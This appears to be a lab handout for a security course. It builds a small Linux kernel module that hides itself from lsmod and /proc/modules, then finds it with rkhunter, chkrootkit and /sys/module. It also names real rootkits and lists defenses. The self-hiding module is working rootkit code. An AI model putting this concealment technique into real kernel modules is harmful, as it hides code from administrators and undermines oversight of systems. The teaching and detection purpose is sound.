# Experiment 10 — Rootkit Installation & Analysis

⚠️ **Run this only inside a disposable VM (snapshot first).** A rootkit will damage anything it touches. Never load it on a host you care about.

## Lab setup
- Ubuntu 20.04 / Debian 11 VM (matching kernel for the rootkit).
- Snapshot the VM **before** loading anything.
- Disable networking on the VM after snapshotting.
- Detection tools installed beforehand:
  ```bash
  sudo apt install -y rkhunter chkrootkit linux-headers-$(uname -r) build-essential
  sudo rkhunter --update
  sudo rkhunter --propupd          # baseline before infection
  ```

## A small educational LKM (no harm — just hides itself)

`hello_rk.c`:
```c
#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/init.h>
#include <linux/list.h>

static struct list_head *prev_module;

static int __init rk_init(void) {
    pr_info("hello_rk: loaded\n");
    /* Hide the module from `lsmod` / /proc/modules */
    prev_module = THIS_MODULE->list.prev;
    list_del(&THIS_MODULE->list);
    return 0;
}

static void __exit rk_exit(void) {
    list_add(&THIS_MODULE->list, prev_module);
    pr_info("hello_rk: unloaded\n");
}

module_init(rk_init);
module_exit(rk_exit);
MODULE_LICENSE("GPL");
MODULE_DESCRIPTION("Minimal educational rootkit — hides itself from lsmod");
```

`Makefile`:
```makefile
obj-m += hello_rk.o
all:
	make -C /lib/modules/$(shell uname -r)/build M=$(PWD) modules
clean:
	make -C /lib/modules/$(shell uname -r)/build M=$(PWD) clean
```

## Procedure

```bash
# 1. Build
make

# 2. Snapshot the VM in your hypervisor BEFORE loading.

# 3. Load
sudo insmod hello_rk.ko
dmesg | tail
lsmod | grep hello_rk         # not visible (hidden!)
cat /proc/modules | grep hello_rk   # not visible either

# 4. Detect
sudo rkhunter --check --skip-keypress
sudo chkrootkit
# Look for "Hidden module" / "Possible LKM rootkit" warnings.

# 5. Hunt manually for hidden modules (inspect /sys/module which the
#    rootkit's simple list_del trick does not clean up).
ls /sys/module/ | grep hello_rk      # still visible here

# 6. Unload (only works because we kept prev_module pointer).
sudo rmmod hello_rk

# 7. Restore the snapshot when done.
```

## Real-world rootkits to read about (do NOT run)
- **Diamorphine** — github.com/m0nad/Diamorphine. LKM for kernels ≤ 5.x; hides files/processes/itself.
- **Reptile** — userland + LKM hybrid; hooks more syscalls.
- **HORSEPILL** — Initramfs-stage rootkit demonstrated at DEF CON 24.

## Defenses to discuss in your report
- Kernel module signing (`CONFIG_MODULE_SIG_FORCE=y`).
- Secure Boot + IMA.
- Read-only root filesystem.
- Auditd + Falco rules for syscall anomalies.
- Periodic file integrity baselines (`AIDE`, `Tripwire`).
